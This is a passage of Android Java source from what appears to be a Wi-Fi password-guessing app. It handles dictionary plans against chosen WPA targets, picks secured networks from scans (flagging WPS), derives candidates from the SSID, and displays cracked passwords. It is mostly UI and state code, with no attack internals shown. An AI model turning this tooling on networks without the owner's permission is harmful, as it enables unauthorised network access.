        /* 终态计划：用之前先重置进度，否则 startConnect 会被终态拦住。 */
        if (wasTerminal) {
            plan.resetProgress();
            plan.save(io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, currentTargetKey()));
            TaskQueue.stopPlanTasks(this);
        }
        selectedPlan = plan;
        /* 计划自带目标快照时，把破解页目标对齐到计划目标 —— 这样 triedSet 键、
         * 服务端 loadPlanForRun 的目标一致性检查都自然对齐，不靠用户手动再选。 */
        if (plan.targetBssid != null && !plan.targetBssid.isEmpty()) {
            targetNet = plan.toNetRecord();
            userPickedTargetThisSession = true;   /* 用户显式选了这份计划 */
            targetState = io.github.wlmosv_png.wpaforge.audit.TargetState
                    .bindTask(this, targetNet);
            updateTargetLabel();
        }
        /* 交接（1.9.114）：与 {@link #adoptSingleDictMode} 完全对称。
         *
         * 用户从单字典改跑计划时，那条单字典待办同样没有意义了 ——
         * 留着它就会「下一本接管前先跑一条计划外的任务」，或者跑完计划又
         * 冒出这条早已忘记的任务。选择即交接，不留孤儿。 */
        final int plainStopped = TaskQueue.stopPlainTasksForTarget(this, currentTargetKey());

        /* 队列缓存必须跟着盘走 —— 否则 liveQueueTaskForTarget() 还会从旧缓存里
         * 读到那条已被作废的 PAUSED 任务，runningMode() 判成单字典，
         * 字典行就停在「已暂停 · 旧字典」不动（真机实测）。 */
        reloadQueueAndRender();

        refreshSkippedForCurrentDict();
        updateDictStatus();
        updateConnectDict();
        refreshPlanLine();
        syncButtons();
        if (plainStopped > 0) {
            appendStreamColored(L.f(
                    "已作废本目标 %d 条单字典待办（改用多字典计划；已试记录不受影响）",
                    "%d single-dictionary task(s) voided for this target "
                            + "(switched to the plan; tried records untouched)",
                    plainStopped), ACCENT);
        }
        Toast.makeText(this, L.f(wasTerminal
                        ? "已启用多字典计划（%d 本，进度已重置）"
                        : "已启用多字典计划（%d 本）",
                        wasTerminal
                                ? "%d-dictionary plan enabled (progress reset)"
                                : "%d-dictionary plan enabled",
                        plan.items.size()), Toast.LENGTH_SHORT).show();
    }

    /**
     * 破解页的轻量计划管理（管理顺序 / 移出计划）。
     *
     * <p>与字典管理页共用**同一份权威计划数据**（按目标键的 plan 文件），
     * 不另造一套、不复制状态。调整直接 {@code DictPlan.move/removeAt} + 落盘，
     * 保存后立即刷新破解页计划展示。
     *
     * <p>运行保护：计划正在执行（RUNNING）时禁改，避免任务错位；
     * 暂停/空闲时可改，已完成字典的进度随条目一起移动（不被清掉）。
     */
    private void showPlanManager() {
        io.github.wlmosv_png.wpaforge.audit.DictPlan p =
                io.github.wlmosv_png.wpaforge.audit.DictPlan.load(
                        io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, currentTargetKey()));
        if (p.items.isEmpty()) {
            showPlanPicker();
            return;
        }
        /* 与字典管理页同一套自愈（1.9.116）：终态计划的活动成员收敛为已停止。
         * 两个页面都会显示成员状态，判据必须一致，否则同一份计划两处不同说法。 */
        if (p.state.isTerminal() && p.settleMembers() > 0) {
            p.save(io.github.wlmosv_png.wpaforge.audit.DictPlan
                    .fileFor(this, currentTargetKey()));
        }
        final io.github.wlmosv_png.wpaforge.audit.DictPlan running = livePlan();
        final boolean executing = running != null
                && running.state == io.github.wlmosv_png.wpaforge.audit.DictPlan.State.RUNNING;

        final boolean terminal = p.state.isTerminal();
        /* 副标题必须如实说明「你为什么看到这个页面」：
         *   ① 计划正在用 → 多字典计划；
         *   ② 计划已终结 → 单字典，这里看的是**上一份**计划（用户从 dictStatus 进来）；
         *   ③ 真没有计划 → 本目标暂无计划。
         * 旧实现只有 ①/③ 两种说法，终态时写「暂无有效计划」—— 明明有一份躺在盘上。 */
        /* 四态副标题。第三态以前写成「本目标暂无有效计划」——
         * 而下面明明白白列着两本字典（真机 2026-12-20），自相矛盾。 */
        final String modeTag = planModeActive()
                ? L.s("当前执行方式：多字典计划", "Mode: multi-dictionary plan")
                : (p.state.isTerminal()
                        ? L.s("当前执行方式：单字典（下面是上一份已结束的计划）",
                                "Mode: single dictionary (the finished plan is shown below)")
                        : L.s("当前执行方式：单字典（下面这份计划还没启用）",
                                "Mode: single dictionary (the plan below is not enabled)"));
        String mgrSub;
        if (executing) {
            mgrSub = L.s("计划正在执行，暂不能调整顺序。\n先暂停或停止，再回来调整。",
                    "Plan is running — pause or stop it first, then reorder.");
        } else if (terminal) {
            mgrSub = L.s("本目标的计划已结束（" + io.github.wlmosv_png.wpaforge.audit.DictPlan
                            .stateLabel(p.state) + "）。\n"
                            + "可调顺序后重新开始，或底部「清理本目标的计划」。",
                    "This target's plan already finished.\nReorder and restart, or clear it below.");
        } else {
            mgrSub = L.s("点 ↑/↓ 调顺序，× 移出本计划。改动立即保存。",
                    "Tap ↑/↓ to reorder, × to remove. Changes save immediately.");
        }
        NetDialog d = new NetDialog(this, L.s("管理计划顺序", "Manage plan order"),
                modeTag + "\n" + mgrSub);

        for (int i = 0; i < p.items.size(); i++) {
            final int idx = i;
            io.github.wlmosv_png.wpaforge.audit.DictPlan.Item it = p.items.get(i);
            final String name = it.name;
            /* 1.9.100：被准入/文件问题挡下的本子，**不得**说成「全部跑完，未命中」。
             *
             * 真机：计划里两本字典的文件已被删除，条目 local=DONE_MISS 且
             * skipReason=「字典文件不存在或为空」，管理页却写着
             * 「全部跑完，未命中」—— 用户会以为这两本真的跑过了、密码不在里面。
             * 事实是它们一条候选都没执行。 */
            final String status = (it.skipReason != null && !it.skipReason.isEmpty())
                    ? L.s("跳过：" + it.skipReason, "skipped: " + it.skipReason)
                    : io.github.wlmosv_png.wpaforge.audit.DictPlan.stateLabel(it.local);
            LinearLayout row = new LinearLayout(this);
            row.setOrientation(LinearLayout.HORIZONTAL);
            row.setGravity(Gravity.CENTER_VERTICAL);
            row.setPadding(px(4), px(6), px(4), px(6));

            TextView nm = new TextView(this);
            nm.setText((i + 1) + ". " + name + "   " + status);
            nm.setTextSize(AmberTheme.FS_ACTION);
            nm.setTextColor(TEXT);
            nm.setSingleLine(true);
            nm.setEllipsize(TextUtils.TruncateAt.END);
            row.addView(nm, new LinearLayout.LayoutParams(0,
                    ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

            // 上移 / 下移 / 移出：直接改同一份 plan 并落盘，再重画本弹窗
            Button up = smallChip(L.s("↑", "↑"), ACCENT, v -> {
                if (executing) { Toast.makeText(this, L.s("计划执行中，暂不能调整", "Plan running — cannot reorder"), Toast.LENGTH_SHORT).show(); return; }
                io.github.wlmosv_png.wpaforge.audit.DictPlan q = io.github.wlmosv_png.wpaforge.audit.DictPlan.load(io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, currentTargetKey()));
                if (q.move(idx, -1)) { q.save(io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, currentTargetKey())); }
                refreshPlanLine(); updateConnectDict(); updateDictStatus();
                d.dismiss(); showPlanManager();
            });
            Button down = smallChip(L.s("↓", "↓"), ACCENT, v -> {
                if (executing) { Toast.makeText(this, L.s("计划执行中，暂不能调整", "Plan running — cannot reorder"), Toast.LENGTH_SHORT).show(); return; }
                io.github.wlmosv_png.wpaforge.audit.DictPlan q = io.github.wlmosv_png.wpaforge.audit.DictPlan.load(io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, currentTargetKey()));
                if (q.move(idx, +1)) { q.save(io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, currentTargetKey())); }
                refreshPlanLine(); updateConnectDict(); updateDictStatus();
                d.dismiss(); showPlanManager();
            });
            Button rm = smallChip(L.s("×", "×"), AmberTheme.DANGER, v -> {
                if (executing) { Toast.makeText(this, L.s("计划执行中，暂不能调整", "Plan running — cannot reorder"), Toast.LENGTH_SHORT).show(); return; }
                io.github.wlmosv_png.wpaforge.audit.DictPlan q = io.github.wlmosv_png.wpaforge.audit.DictPlan.load(io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, currentTargetKey()));
                if (q.removeAt(idx)) { q.save(io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, currentTargetKey())); }
                refreshPlanLine(); updateConnectDict(); updateDictStatus();
                d.dismiss(); showPlanManager();
            });
            row.addView(up);
            row.addView(down);
            row.addView(rm);
            d.addView(row);
        }

        /* 启用入口（1.9.113）。放在最上面 —— 用户进这一页最常见的目的就是
         * 「把这份排好的计划用起来」，而不是调顺序。
         *
         * 1.9.112 之前这个能力只存在于 picker，而 picker 只在「没建过计划」时可达，
         * 于是建过计划的人永远启用不了（见 activatePlan 的注释）。 */
        if (!planModeActive()) {
            d.addItem(L.s(
                            terminal
                                    ? "启用这份计划（进度会重置，字典与顺序保留）"
                                    : "启用这份计划（开始按这个顺序跑）",
                            terminal
                                    ? "Enable this plan (progress reset, dictionaries & order kept)"
                                    : "Enable this plan (run in this order)"),
                    dd -> {
                        if (executing) {
                            Toast.makeText(this, L.s("计划正在执行，先暂停或停止",
                                    "Plan is running — pause or stop first"),
                                    Toast.LENGTH_SHORT).show();
                            return;
                        }
                        io.github.wlmosv_png.wpaforge.audit.DictPlan q =
                                io.github.wlmosv_png.wpaforge.audit.DictPlan.load(
                                        io.github.wlmosv_png.wpaforge.audit.DictPlan
                                                .fileFor(this, currentTargetKey()));
                        d.dismiss();
                        activatePlan(q);
                    });
        }

        d.addItem(L.s("管理字典（完整）", "Manage dictionaries (full)"), dd -> {
            startActivity(new android.content.Intent(this, DictActivity.class));
        });
        // 清理：删除本目标的计划 + 作废其残留任务。**不删字典文件、不碰 triedSet/账本。**
        d.addItem(L.s("清理本目标的计划（不动字典文件与历史）",
                        "Clear this target's plan (keeps dict files & history)"),
                dd -> confirmClearPlan());
        // 重置进度：保留成员与顺序，只把「跑到哪 / 什么结论」清零（与删除不同）。
        d.addItem(L.s("重置进度（保留字典与顺序）",
                        "Reset progress (keep dictionaries & order)"),
                dd -> {
                    if (executing) {
                        Toast.makeText(this, L.s("计划执行中，先暂停或停止",
                                "Plan is running — pause or stop first"), Toast.LENGTH_SHORT).show();
                        return;
                    }
                    io.github.wlmosv_png.wpaforge.audit.DictPlan q =
                            io.github.wlmosv_png.wpaforge.audit.DictPlan.load(
                                    io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, currentTargetKey()));
                    q.resetProgress();
                    q.save(io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, currentTargetKey()));
                    TaskQueue.stopPlanTasks(this);
                    refreshPlanLine();
                    updateConnectDict();
                    updateDictStatus();
                    Toast.makeText(this, L.s("已重置进度，可重新开始",
                            "Progress reset; ready to start"), Toast.LENGTH_SHORT).show();
                });
        /* 改回单字典：只在**确实处于计划模式**时出现。
         * 没启用时点它什么也不会变 —— 一个点了没反应的按钮比没有更糟。 */
        if (planModeActive()) {
            d.addItem(L.s("改回单字典模式", "Switch back to single dictionary"),
                    dd -> {
                        leavePlanMode();
                        updateDictStatus();
                        updateConnectDict();
                        refreshPlanLine();
                        syncButtons();
                        Toast.makeText(this, L.s("已切回单字典模式，点字典可重新选择",
                                "Back to single-dictionary mode; tap the dictionary to pick"),
                                Toast.LENGTH_SHORT).show();
                    });
        }
        d.setNegative(L.s("关闭", "Close"), null);
        d.show();
    }

    /**
     * 清理本目标的计划：删计划文件 + 作废该计划派生的残留任务。
     *
     * <p>严格边界：**不删任何字典原文件**，**不删 TriedSet / AttemptLedger**，
     * 也不影响其它 Wi-Fi 目标的计划。删完立即回到单字典模式。
     */
    private void confirmClearPlan() {
        NetDialog c = new NetDialog(this, L.s("清理本目标的计划", "Clear this target's plan"),
                L.s("将删除本目标的多字典计划与它的残留任务。\n\n"
                        + "不会删除：字典文件、已试记录、执行账本、其它 Wi-Fi 的计划。",
                        "Deletes this target's plan and its leftover tasks.\n\n"
                                + "Kept: dictionary files, tried records, attempt ledger, other targets' plans."));
        c.setNegative(L.s("取消", "Cancel"), null);
        c.setDanger(L.s("清理", "Clear"), dd -> {
            String key = currentTargetKey();
            io.github.wlmosv_png.wpaforge.audit.DictPlan.delete(this, key);
            int killed = TaskQueue.stopPlanTasks(this);
            int removed = TaskQueue.removePlanTasks(this);
            leavePlanMode();
            queueCache.clear();
            queueCache.addAll(TaskQueue.load(this));
            renderQueue();
            updateDictStatus();
            updateConnectDict();
            refreshPlanLine();
            Toast.makeText(this, L.f("已清理计划（作废 %d 条，移除 %d 条残留任务）",
                            "Plan cleared (%d invalidated, %d removed)",
                            killed + removed, removed),
                    Toast.LENGTH_LONG).show();
        });
        c.show();
    }


    private void loadDictFile(io.github.wlmosv_png.wpaforge.audit.DictStore.Entry e) {
        /* 准入校验 —— 第二道防线（2026-12-05 P0 整改 F-02）。
         *
         * 第一道是 showDictPicker 的列表过滤，但那只是「提前告知」。
         * 这里再查一次，因为存在这些绕过路径：
         *   · 恢复状态（restoreDictIfPossible 直接调 applyDict，不经选择器）
         *   · 计划模式（DictPlan 里存的是路径，选中时字典可能已被隔离）
         *   · 历史任务重跑（task.dictPath 指向一本后来被停用的字典）
         *   · 别的入口直接调本方法
         *
         * 拒绝时**不清空当前字典**、**不静默回退** —— 只说清原因。 */
        {
            io.github.wlmosv_png.wpaforge.audit.AssetStore __store =
                    io.github.wlmosv_png.wpaforge.audit.AssetStore.load(
                            io.github.wlmosv_png.wpaforge.audit.AssetStore.fileFor(getFilesDir()));
            io.github.wlmosv_png.wpaforge.audit.DictAdmission.Decision __d =
                    io.github.wlmosv_png.wpaforge.audit.DictAdmission.check(e, __store);
            if (!__d.allowed) {
                appendLog(L.f("未加载 %s：%s", "Not loaded %s: %s", e.name, __d.reason));
                /* U-03 弹窗统一（2026-12-05）：纯提示，换成 NetDialog.info，
                 * 与「还没有可用字典」等其余提示同一张卡片。 */
                io.github.wlmosv_png.wpaforge.ui.NetDialog.info(this,
                        L.s("这本字典不可用", "This dictionary cannot be used"),
                        __d.reason + "\n\n"
                                + L.s("当前字典保持不变。",
                                      "The current dictionary is unchanged."));
                return;
            }
        }

        /* 1.9.114：不在这里切跑法 —— 读盘可能失败，而且用户选的可能就是
         * 计划里正在用的那一本。交接在 applyDict 成功后做。 */
        appendLog(L.f("正在读取 %s ...", "Reading %s ...", e.name));
        new Thread(() -> {
            java.util.List<Candidate> list = null;
            String err = null;
            try {
                list = io.github.wlmosv_png.wpaforge.audit.DictStore.load(e, DICT_LOAD_LIMIT);
            } catch (Throwable t) {
                err = t.getClass().getSimpleName()
                        + (t.getMessage() == null ? "" : ": " + t.getMessage());
            }
            final java.util.List<Candidate> rl = list;
            final String re = err;
            ui.post(() -> {
                if (re != null) {
                    appendLog(L.f("读取失败: %s", "Failed to read: %s", re));
                    io.github.wlmosv_png.wpaforge.ui.NetDialog.info(this,
                            L.s("字典太大，读不进来", "Dictionary too large"),
                            L.s("这个字典超出本机可用内存。\n\n"
                                            + "建议改用内置的 TOP 榜（几百到几千条），\n"
                                            + "或先用「按目标派生」生成针对性候选 ——\n"
                                            + "几十条就覆盖最常见的场景，而且快得多。",
                                    "This dictionary exceeds available memory.\n\n"
                                            + "Use a built-in TOP list (hundreds to thousands)\n"
                                            + "or derive candidates from the SSID — a few dozen\n"
                                            + "entries cover the common cases and run far faster."));
                    return;
                }
                /* 空结果**不得**替换当前字典（2026-12-05，P0）。
                 *
                 * 旧实现无条件 applyDict(rl, ...)：选中一本读不出内容的字典
                 * （被删、被截断、不是 UTF-8、或全是非法字符）时，
                 * applyDict 对空列表走 clearDictionary() + DictSnapshotStore.clear()
                 * —— 用户点一下「选这本字典」，界面报「已清空」，
                 * 原来那本可用字典连同持久化快照一起没了。
                 *
                 * 与 deriveFromTarget / buildGenericDict 同一纪律：
                 * 拿不到内容就不动现状，并把真实原因说清楚。
                 */
                if (rl == null || rl.isEmpty()) {
                    io.github.wlmosv_png.wpaforge.audit.DictStore.LoadStatus ls =
                            io.github.wlmosv_png.wpaforge.audit.DictStore.lastLoadStatus();
                    String why = io.github.wlmosv_png.wpaforge.audit.DictStore.lastLoadNote();
                    String detail;
                    switch (ls) {
                        case NOT_UTF8:
                            detail = L.s("这本字典不是合法 UTF-8（或含非 ASCII 字符），"
                                            + "没有任何一条能用作 WPA 口令。\n\n" + why,
                                    "This dictionary is not valid UTF-8 (or contains non-ASCII "
                                            + "characters); no entry can be a WPA passphrase.\n\n" + why);
                            break;
                        case IO_ERROR:
                            detail = L.s("读取中途出错，没拿到完整内容。\n\n" + why,
                                    "Reading failed midway; the content is incomplete.\n\n" + why);
                            break;
                        case MISSING:
                            detail = L.s("文件已经不在了（可能被删除或改名）。\n\n" + why,
                                    "The file is gone (deleted or renamed).\n\n" + why);
                            break;
                        case EMPTY:
                        default:
                            detail = L.s("文件能读，但没有任何一条满足 WPA 口令要求"
                                            + "（8–63 个 ASCII 可打印字符）。\n\n"
                                            + "当前字典保持不变。",
                                    "The file is readable, but no entry meets the WPA passphrase "
                                            + "rule (8-63 printable ASCII characters).\n\n"
                                            + "The current dictionary is unchanged.");
                            break;
                    }
                    appendLog(L.f("未加载 %s：%s", "Not loaded %s: %s", e.name, ls));
                    io.github.wlmosv_png.wpaforge.ui.NetDialog.info(this,
                            L.s("这本字典没有可用内容", "This dictionary has no usable entries"),
                            detail);
                    return;
                }
                // 统一走 applyDict：显示 + 工作台快照 + 持久化 一处收口。
                applyUserDict(rl, e.name, e.file.getAbsolutePath(), SRC_FILE);
                if (rl.size() >= DICT_LOAD_LIMIT) {
                    dictLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.WARN, e.name,
                            L.f("注意: 已达上限 %d 条，后面的没读进来",
                                    "Note: hit the %d limit - the rest was not loaded",
                                    DICT_LOAD_LIMIT), null);
                }
                if (rl.size() > 300) {
                    /* 2026-12-05：这里原来把**条数**当秒数传给 humanTime ——
                     * 336 条会写成「约 336 分钟跑完（实测约 1 秒/条）」，
                     * 与全 App 统一的 RateModel（6 秒/条）差 6 倍，
                     * 而且正好落在用户最相信的「刚加载完」那一刻。
                     *
                     * 现在走 RateModel（唯一耗时来源），不再硬编码 1 秒/条。 */
                    dictLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.INFO, e.name,
                            L.f("提示: 约 %s 跑完",
                                    "About %s to finish",
                                    io.github.wlmosv_png.wpaforge.audit.RateModel
                                            .estimateText(rl.size())), null);
                }
            });
        }).start();
    }

    /**
     * 审计页的「按 SSID 派生」：先要一个目标。
     *
     * 已有目标（破解页选过）就直接用，否则让用户现场挑一个。
     * 挑完调 deriveFromTarget() —— 与破解页共用同一条实现，
     * 不复制逻辑，避免两边行为漂移。
     */
    private void pickTargetForDerive() {
        pickTargetForDerive(false);
    }

    private void pickTargetForDerive(boolean toAudit) {
        if (targetNet != null) {
            /* U-03 弹窗统一（2026-12-05）：原实现是系统 AlertDialog.Builder 的
             * setTitle / setMessage / setPositive / setNeutral / setNegative ——
             * 浅色 Material 卡片 + 系统圆角 + 三按钮挤在右下，夹在一堆琥珀深色
             * NetDialog 中间，是本 App 视觉断层最明显的一处（真机截图 o236 取证）。
             *
             * 现在改成与「选择字典」完全同构的 NetDialog：标题 + 当前目标卡
             * （靶心图标 + 名称 + 信号/加密/信道副标题）+ 三按钮等分整行。
             * 按钮顺序由 NetDialog.leadCount 保证恒为 [重新选, 取消, 就用这个]，
             * 与系统 AlertDialog 的语义顺序一致，用户不用重新学。 */
            final io.github.wlmosv_png.wpaforge.ui.NetDialog d =
                    new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                            L.s("按目标派生", "Derive from target"),
                            L.s("当前目标", "Current target"));
            d.addIconItem(io.github.wlmosv_png.wpaforge.ui.DictIcons.Kind.TARGET,
                    targetNet.displayName(),
                    targetNet.rssi + " dBm · " + targetNet.security
                            + " · ch" + targetNet.channel,
                    true, null);
            d.addHint(L.s("直接用它派生，还是重新选一个？",
                    "Use it as-is, or pick another network?"));
            d.setNeutral(L.s("重新选", "Pick another"),
                    dd -> chooseTargetThenDerive(toAudit));
            d.setNegative(L.s("取消", "Cancel"), null);
            d.setPositive(L.s("就用这个", "Use this"),
                    dd -> deriveFromTarget(toAudit));
            d.show();
        } else {
            chooseTargetThenDerive(toAudit);
        }
    }

    /** 选一个加密目标，选完立即派生 */
    private void chooseTargetThenDerive() {
        chooseTargetThenDerive(false);
    }

    private void chooseTargetThenDerive(final boolean toAudit) {
        if (lastRecords.isEmpty()) {
            Toast.makeText(this, L.s("还没有扫描结果，请先去观测页",
                    "No scan results yet. Go to the Observe tab first."),
                    Toast.LENGTH_SHORT).show();
            return;
        }
        List<String> labels = new ArrayList<>();
        final List<NetRecord> sel = new ArrayList<>();
        for (NetRecord r : lastRecords) {
            if (r.security == NetRecord.Security.OPEN) continue;
            labels.add(r.displayName() + "  (" + r.rssi + "dBm)");
            sel.add(r);
        }
        if (sel.isEmpty()) {
            Toast.makeText(this, L.s("扫描结果里没有加密网络",
                    "No secured networks in the scan results"),
                    Toast.LENGTH_SHORT).show();
            return;
        }
        final NetRecord[] arr = sel.toArray(new NetRecord[0]);
        /* U-03 弹窗统一（2026-12-05）：原实现是系统 setItems 的纯文本列表，
         * 一行一个 SSID，没有图标、没有副标题、没有选中态，跟「选择字典」那张
         * 有靶心图标 + 条数副标题 + 圆角卡片的列表完全不是一个东西。
         *
         * 现在逐项 addIconItem，副标题给「信号 dBm · 加密 · 信道」——
         * 用户在选之前就能判断哪个值得试，而不是只看名字猜。 */
        final io.github.wlmosv_png.wpaforge.ui.NetDialog d =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.s("选择要派生的目标", "Pick a target to derive from"),
                        L.f("共 %d 个加密网络", "%d secured network(s)", arr.length));
        for (int i = 0; i < arr.length; i++) {
            final io.github.wlmosv_png.wpaforge.core.NetRecord r = arr[i];
            d.addIconItem(io.github.wlmosv_png.wpaforge.ui.DictIcons.Kind.TARGET,
                    r.displayName(),
                    r.bssid + " · " + r.rssi + " dBm · " + r.security + " · ch" + r.channel
                            + (r.wpsSupported ? " · WPS" : ""),
                    false, dd -> {
                        onTargetPicked(r);
                        deriveFromTarget(toAudit);
                    });
        }
        d.setNegative(L.s("取消", "Cancel"), null);
        d.show();
    }

    /**
     * 写一条记录到「其他审计操作」频道（历史调用点的兼容入口）。
     *
     * <p>1.9.44 起运行记录分成四个频道。恢复配置、旧派生清理、字典管理页的提示等
     * 既不属于「离线校验」也不属于「字典操作」，统一落到 {@code other}，
     * 不再污染离线校验频道；材料导入走 {@code auditLine}，字典操作走 {@code dictLine}。
     */
    private void appendLog(String line) {
        runLog.other.add(System.currentTimeMillis(),
                io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.INFO, "", line, null);
        renderChannelRecords();
    }

    /**
     * 渲染日志：时间戳暗色、正文按级别上色。
     *
     * <p><b>只有本来就在底部时才自动滚底</b> —— 用户手动往上翻看历史时，
     * 新的一行不该把他拽回去。
     */
    private void renderLog(java.util.List<io.github.wlmosv_png.wpaforge.audit.RunLog.Line> lines,
                           TextView target, ScrollView scroll, String emptyHint) {
        if (target == null) return;
        boolean stayBottom = true;
        if (scroll != null && scroll.getChildAt(0) != null) {
            View child = scroll.getChildAt(0);
            stayBottom = scroll.getScrollY() + scroll.getHeight() >= child.getHeight() - 8;
        }
        if (lines.isEmpty()) {
            target.setText(emptyHint);
            target.setTextColor(AmberTheme.TEXT_FAINT);
            return;
        }
        android.text.SpannableStringBuilder sb = new android.text.SpannableStringBuilder();
        for (io.github.wlmosv_png.wpaforge.audit.RunLog.Line ln : lines) {
            int s0 = sb.length();
            sb.append(ln.clock());
            sb.setSpan(new android.text.style.ForegroundColorSpan(AmberTheme.TEXT_FAINT),
                    s0, sb.length(), android.text.Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
            sb.append("  ");
            int s1 = sb.length();
            sb.append(ln.text);
            sb.setSpan(new android.text.style.ForegroundColorSpan(logColor(ln.kind)),
                    s1, sb.length(), android.text.Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
            sb.append("\n");
        }
        target.setTextColor(AmberTheme.TERM_FG);
        target.setText(sb);
        if (stayBottom && scroll != null) {
            final ScrollView sc = scroll;
            sc.post(() -> sc.fullScroll(View.FOCUS_DOWN));
        }
    }

    /** 请求停止：调真正的 engine.cancel()，并说明「已请求、等退出」，不假报成功。 */
    private void stopOfflineRun() {
        io.github.wlmosv_png.wpaforge.audit.AuditEngine eng = runningEngine;
        if (eng == null) {
            // 没有引擎可停（可能任务属于上一次会话的实例）—— 也要给用户一句话，
            // 不能点了没反应。
            auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.INFO,
                    L.s("当前实例没有正在运行的引擎（任务可能来自上一次会话）。",
                            "This instance holds no running engine (the task may belong to a "
                                    + "previous session)."));
            renderInflight();
            return;
        }
        eng.cancel();
        io.github.wlmosv_png.wpaforge.audit.OfflineRunGuard.markCancel(
                System.currentTimeMillis());
        auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.CANCEL,
                L.s("已请求停止，等待引擎退出…", "Stop requested, waiting for the engine to exit..."));
        // 取消是协作式的：引擎只在遍历候选时检查标志位。若线程被系统冻结或阻塞，
        // 它会一直不返回 —— 没有看门狗的话界面上的"运行中"永远不解锁，
        // 开始按钮永久置灰、停止也无效，只能杀进程。
        startStallWatchdog();
    }

    /** 每秒一次：取消后超时未退出就强制解锁，并如实写一条「已取消（强制解锁）」。 */
    private final Runnable stallTick = new Runnable() {
        @Override public void run() {
            if (!offlineBusy
                    && !io.github.wlmosv_png.wpaforge.audit.OfflineRunGuard.held()) return;
            long now = System.currentTimeMillis();
            if (io.github.wlmosv_png.wpaforge.audit.OfflineRunGuard
                    .stalled(now, io.github.wlmosv_png.wpaforge.audit
                            .OfflineRunGuard.DEFAULT_STALL_MS)) {
                long waited = io.github.wlmosv_png.wpaforge.audit.OfflineRunGuard
                        .DEFAULT_STALL_MS / 1000L;
                io.github.wlmosv_png.wpaforge.audit.OfflineRunGuard.forceRelease();
                offlineBusy = false;
                runningEngine = null;
                workbench.endRun();
                io.github.wlmosv_png.wpaforge.OfflineRunStore.clearInflight(MainActivity.this);
                auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.CANCEL, "",
                        L.f("引擎在 %d 秒内没有退出，界面已强制解锁。这一轮既不是命中也不是未命中。",
                                "The engine did not exit within %d s; the UI was force-unlocked. "
                                        + "This run is neither a hit nor a miss.", waited),
                        L.s("原因：取消是协作式的，线程被系统冻结或阻塞时不会立刻返回。",
                                "Reason: cancellation is cooperative - a frozen or blocked thread "
                                        + "will not return promptly."));
                setVerdict(verdictOf(
                        io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.State.CANCELLED,
                        lastEntry, frozenMaterialName, workbench.dictionary(),
                        offlineLastTested, 0, "",
                        L.f("引擎未在 %d 秒内退出（已强制解锁）",
                                "engine did not exit within %d s (force-unlocked)", waited)));
                renderAudit();
                renderOfflineVerdict();
                return;
            }
            ui.postDelayed(this, 1000L);
        }
    };

    private void startStallWatchdog() {
        ui.removeCallbacks(stallTick);
        ui.postDelayed(stallTick, 1000L);
    }

    private void stopStallWatchdog() {
        ui.removeCallbacks(stallTick);
    }

    // ---- 结果卡 ----

    /** 状态 -> 颜色。 */
    private int verdictColor(io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.State st) {
        switch (st) {
            case HIT:          return AmberTheme.OK;
            case MISS:         return AmberTheme.WARN;
            case CANCELLED:    return AmberTheme.ACCENT_SOFT;
            case BAD_MATERIAL: return AmberTheme.WARN;
            case FAILED:       return AmberTheme.DANGER;
            default:           return AmberTheme.TEXT_DIM;
        }
    }

    /** 状态 -> 标题。 */
    private String verdictLabel(io.github.wlmosv_png.wpaforge.audit.OfflineVerdict v) {
        switch (v.state) {
            case HIT:          return L.s("命中", "Hit");
            case MISS:         return L.s("未找到匹配密码", "No matching password");
            case CANCELLED:    return L.s("■ 已取消（未跑完，不能算未命中）",
                                          "■ Cancelled (incomplete - not a miss)");
            case BAD_MATERIAL: return L.s("⚠ 材料异常（未执行）", "⚠ Material problem (not executed)");
            case FAILED:       return L.s("执行失败", "Failed");
            default:           return L.s("最近结果", "Last result");
        }
    }

    /** 写结果：存模型 + 持久化 + 刷新界面（总览、结果卡、步骤状态一起走）。 */
    private void setVerdict(io.github.wlmosv_png.wpaforge.audit.OfflineVerdict v) {
        lastVerdict = v;
        io.github.wlmosv_png.wpaforge.OfflineRunStore.save(this, v);
        renderOfflineVerdict();
        renderAudit();
    }

    private View kvRow(String k, String val) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        TextView kk = new TextView(this);
        kk.setText(k);
        kk.setTextSize(AmberTheme.FS_SMALL);
        kk.setTextColor(AmberTheme.TEXT_FAINT);
        kk.setMinWidth(px(56));
        row.addView(kk);
        TextView vv = new TextView(this);
        vv.setText(val);
        vv.setTextSize(AmberTheme.FS_SMALL);
        vv.setTextColor(TEXT_DIM);
        vv.setLineSpacing(px(3), 1f);
        row.addView(vv, new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        return row;
    }

    private String fmtStamp(long epochMs) {
        if (epochMs <= 0) return "—";
        return new java.text.SimpleDateFormat("MM-dd HH:mm:ss", java.util.Locale.ROOT)
                .format(new java.util.Date(epochMs));
    }

    /** 命中口令的默认显示：固定掩码（只露长度区间，不露任何内容）。 */
    private String maskPw(String s) {
        int n = Math.max(6, Math.min(16, s == null ? 0 : s.length()));
        return new String(new char[n]).replace('\0', '\u2022');
    }

    /** 命中行：密码默认隐藏，可显示 / 复制。 */
    private View hitRow(final io.github.wlmosv_png.wpaforge.audit.OfflineVerdict v) {
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
